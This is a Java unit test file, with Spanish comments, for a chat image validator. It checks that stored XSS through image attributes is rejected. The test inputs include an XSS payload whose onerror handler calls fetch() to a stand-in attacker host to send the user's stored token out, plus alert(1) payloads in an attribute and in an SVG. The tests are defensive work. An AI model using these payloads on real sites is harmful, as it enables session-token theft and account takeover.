package com.unimatch.service;

import com.unimatch.exception.ApiException;
import org.junit.jupiter.api.Test;
import java.util.Arrays;
import java.util.Base64;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

/**
 * Regresión del XSS almacenado en el chat: solo se aceptan imágenes en Base64 estricto,
 * con formato reconocible (JPEG, PNG, GIF o WebP) y dentro del tamaño máximo.
 */
class ImagenChatTest {

    static final byte[] PNG = { (byte) 0x89, 'P', 'N', 'G', '\r', '\n', 0x1A, '\n', 0, 0, 0, 0x0D };
    static final byte[] JPEG = { (byte) 0xFF, (byte) 0xD8, (byte) 0xFF, (byte) 0xE0, 0, 0x10 };

    private static String b64(byte[] bytes) {
        return Base64.getEncoder().encodeToString(bytes);
    }

    @Test
    void acceptsPngAndJpegAndReturnsTheSameBase64() {
        assertThat(ImagenChat.validar(b64(PNG))).isEqualTo(b64(PNG));
        assertThat(ImagenChat.validar(b64(JPEG))).isEqualTo(b64(JPEG));
    }

    @Test
    void rejectsMarkupThatWouldBreakOutOfTheImgAttribute() {
        String payload = "x\" onerror=\"fetch('https://atacante/?t='+localStorage.unimatch_token)";

        assertThatThrownBy(() -> ImagenChat.validar(payload))
                .isInstanceOf(ApiException.class)
                .hasMessage("La imagen no es válida.");
    }

    @Test
    void rejectsValidBase64AppendedWithMarkup() {
        assertThatThrownBy(() -> ImagenChat.validar(b64(PNG) + "\" onerror=\"alert(1)"))
                .isInstanceOf(ApiException.class);
    }

    @Test
    void rejectsEmptyOrMissingImage() {
        assertThatThrownBy(() -> ImagenChat.validar(null)).isInstanceOf(ApiException.class);
        assertThatThrownBy(() -> ImagenChat.validar("  ")).isInstanceOf(ApiException.class);
    }

    @Test
    void rejectsUnsupportedFormatsSuchAsSvg() {
        String svg = b64("<svg xmlns='http://www.w3.org/2000/svg' onload='alert(1)'/>".getBytes());

        assertThatThrownBy(() -> ImagenChat.validar(svg))
                .isInstanceOf(ApiException.class)
                .hasMessage("Formato de imagen no permitido (usa JPG, PNG, GIF o WebP).");
    }

    @Test
    void rejectsImagesLargerThanTheLimit() {
        byte[] grande = Arrays.copyOf(JPEG, ImagenChat.MAX_BYTES + 1);

        assertThatThrownBy(() -> ImagenChat.validar(b64(grande)))
                .isInstanceOf(ApiException.class)
                .hasMessage("La imagen es demasiado grande (máx. 5 MB).");
    }
}
